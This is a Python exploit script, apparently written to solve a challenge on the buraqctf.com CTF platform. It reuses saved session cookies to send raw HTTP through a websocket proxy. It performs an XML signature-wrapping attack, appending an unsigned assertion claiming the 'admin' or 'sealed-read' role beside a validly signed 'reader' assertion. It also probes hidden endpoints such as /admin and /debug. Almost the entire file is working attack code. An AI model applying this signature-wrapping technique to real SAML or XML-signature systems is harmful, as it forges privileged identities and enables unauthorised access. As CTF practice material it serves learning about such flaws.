import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def raw_ws(raw_bytes):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                await ws.send(raw_bytes)
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                return resp
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(2)
            else:
                raise

async def main():
    # Get assertion
    r = await raw_ws(b'POST /assertion HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}')
    xml = json.loads(r.decode().split('\r\n\r\n', 1)[1])['xml']
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Get admin identity and capture FULL response
    wrapped = json.dumps({"xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion></Envelope>'})
    
    await asyncio.sleep(0.5)
    r = await raw_ws(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(wrapped)}\r\nConnection: close\r\n\r\n{wrapped}'.encode())
    full_resp = r.decode('utf-8', errors='replace')
    print("FULL admin verify response:")
    print(full_resp)
    print("---")
    
    # Check the reader response too
    await asyncio.sleep(0.5)
    verify_body = json.dumps({"xml": xml})
    r = await raw_ws(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(verify_body)}\r\nConnection: close\r\n\r\n{verify_body}'.encode())
    full_resp = r.decode('utf-8', errors='replace')
    print("FULL reader verify response:")
    print(full_resp)
    print("---")
    
    # Check the sealed-read response
    await asyncio.sleep(0.5)
    sealed_xml_wrapped = json.dumps({"xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>sealed-read</Role></Assertion></Envelope>'})
    r = await raw_ws(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(sealed_xml_wrapped)}\r\nConnection: close\r\n\r\n{sealed_xml_wrapped}'.encode())
    full_resp = r.decode('utf-8', errors='replace')
    print("FULL sealed-read verify response:")
    print(full_resp)
    print("---")
    
    # Check the / response for more info
    await asyncio.sleep(0.5)
    r = await raw_ws(b'GET / HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n')
    print("Root response:")
    print(r.decode('utf-8', errors='replace'))
    print("---")
    
    # Maybe there's /help or /api endpoint
    for path in ['/help', '/api', '/docs', '/endpoints', '/routes', '/debug', '/admin', '/status', '/info']:
        await asyncio.sleep(0.3)
        r = await raw_ws(f'GET {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'.encode())
        resp = r.decode('utf-8', errors='replace')
        # Check if it's not the standard 400 error
        if '{"error":"request rejected"}' not in resp and 'Error' not in resp:
            print(f'\n!!! Non-standard response from GET {path}:')
            print(resp)

asyncio.run(main())
